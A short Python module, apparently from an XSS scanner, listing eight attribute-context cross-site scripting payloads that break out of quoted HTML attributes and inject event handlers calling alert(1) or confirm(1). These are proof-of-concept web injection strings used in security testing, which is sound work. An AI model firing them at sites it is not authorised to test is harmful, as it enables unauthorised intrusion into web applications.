"""
负责：属性payload
(不同上下文payload)
"""

ATTR_PAYLOADS = [
    "\" onfocus=alert(1) autofocus=\"",
    "' onmouseover=alert(1) '",
    "\" onclick=alert(1) \"",
    # 新增
    "\" onmouseover=alert(1) //",
    "\" onerror=alert(1) \"",
    "' onload=alert(1) '",
    "' onfocus=alert(1) autofocus='",
    "\" onmouseover=confirm(1) x=\"",
]